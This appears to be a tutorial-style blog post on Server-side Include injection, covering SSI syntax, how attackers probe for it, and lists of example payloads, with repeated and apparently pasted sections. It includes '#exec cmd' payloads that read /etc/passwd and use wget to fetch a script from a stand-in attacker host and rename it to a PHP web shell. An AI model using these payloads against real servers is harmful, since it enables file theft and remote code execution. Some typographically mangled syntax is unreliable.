
SSI has a simple syntax: <! --#directive parameter=value parameter=value -->. 

The first step for the attacker(s) will be to determine if a web application is vulnerable by checking if the characters/operators used in SSI are properly validated. These are: < ! # = / . “ → and [a-zA-Z0–9].


SSI injection attacks
SSI (Server-side Include) injection is a server-side exploit that enables an attacker to inject code into a web application/server and execute it upon the next page load, locally, by the webserver. As is so often the case with injection attacks, without proper validation of user input, the server will execute the malicious code when the time comes, and the attack will be successful.

This post looks at what SSI injection attacks are, how they work, and what you can do to avoid them.

What are Server-side includes (SSIs)?

SSIs are directives found within a web application’s HTML code and are used to provide an HTML page with dynamic content. Take, for example, a web application that contains multiple pages, with each one needing a different header or footer. Rather than code for each of these manually, one can include SSIs in the HTML to dynamically inject the required content into each page.

SSIs are similar to Common Gateway Interfaces (CGIs) in that they allow for standardized data to be exchanged between external applications and servers. However, SSIs are used to execute certain actions before the current page is loaded or while it’s being viewed. The web server scans the HTML for SSI directives and runs them in sequence before displaying the page to the user.

SSI has a simple syntax: <! --#directive parameter=value parameter=value -->. Directives are typically placed inside HTML comments so that unless SSI is enabled on the server, users do not see the SSI directives on the page without looking at its source.

Examples of SSI injections

Below are some simple examples of SSIs. SSIs all use “#” directives.

Display the appropriate header on a specific page

<! –-#include virtual=“/header.html” —>

Display the date on a specific page

<! --#echo var=“DATE_LOCAL” —>

SSI directives can execute shell commands and access, alter, add, or delete files on the server. As you may have guessed, that’s where the fun begins…

What is SSI injection?

SSI injection exploits a web application’s failure to sanitize user-supplied input before inserting the data into a server-side HTML file (think web form or login page). A vulnerable web application will execute the user-supplied input and display the result onto the page in question the next time it loads.

With malicious input, this could result in the web server executing ssh commands on behalf of the attacker, which can lead to the server displaying extremely sensitive files, like /etc/passwd, among many other undesirable outcomes.

Examples of the above would be:

<! –-#exec cmd=“whoami” —>
<! –-#exec cmd=“cat /etc/passwd” —>
How does SSI injection work?

The first step for the attacker(s) will be to determine if a web application is vulnerable by checking if the characters/operators used in SSI are properly validated. These are: < ! # = / . “ → and [a-zA-Z0–9].

The next step will be to check if the server hosts any pages with the .stm, .shtm, or .shtml. While it is entirely possible (and recommended, in fact) to support SSI without resorting to these pages, odds are the server supports SSI if they’re present.

Once the attacker has determined that the web application is vulnerable, they can move on to carrying out the attack — which is one of the more straightforward attacks I’ve documented.

The attacker could start by injecting innocuous SSI commands at first to make sure everything is working correctly. They could send the following command:

<! –-#echo var=“DATE_LOCAL” —>

If the server responds with the local time and date, the attacker now knows that the server is exploitable and can start sending malicious SSI commands to the server. Examples of such commands are:

List files and directories in Linux

<! –-#exec cmd=“ls” —>

Access root directories in Linux

<! –-#exec cmd=“cd /root/dir/” —>

Download and execute a malicious script

<! –-#exec cmd=“wget http://attackersite.com/evilscript.txt | rename evilscript.txt funhappyscript.php” —>

List files in directories in Windows

<! –-#exec cmd=“dir” —>

Display the current document’s filename

<! –-#echo var=“DOCUMENT_NAME” —>

Display the current document’s path and filename

<! –-#echo var=“DOCUMENT_URI” —>

Change the date and time output format

<! –-#config timefmt=“A %B %d %Y %r” —>

Display the size of a file

<! –-#fsize file=“ssi.shtml” —>

Display the appropriate header on a specific page

<! –-#include virtual=“/header.html” —>

Display the date on a specific page

<! --#echo var=“DATE_LOCAL” —>

<! –-#exec cmd=“whoami” —>
<! –-#exec cmd=“cat /etc/passwd” —>




Linux:

List files of directory:

<!--#exec cmd="ls" -->

Access directories:

<!--#exec cmd="cd /root/dir/">

Execution script:

<!--#exec cmd="wget http://mysite.com/shell.txt | rename shell.txt shell.php" -->

Windows:

List files of directory:

<!--#exec cmd="dir" -->

Access directories:

<!--#exec cmd="cd C:\admin\dir">

Example 2
Other SSI examples that can be used to access and set server information:

To change the error message output:

<!--#config errmsg="File not found, informs users and password"-->

To show current document filename:

<!--#echo var="DOCUMENT_NAME" -->

To show virtual path and filename:

<!--#echo var="DOCUMENT_URI" -->

Using the “config” command and “timefmt” parameter, it is possible to control the date and time output format:

<!--#config timefmt="A %B %d %Y %r"-->

Using the “fsize” command, it is possible to print the size of selected file:

<!--#fsize file="ssi.shtml" -->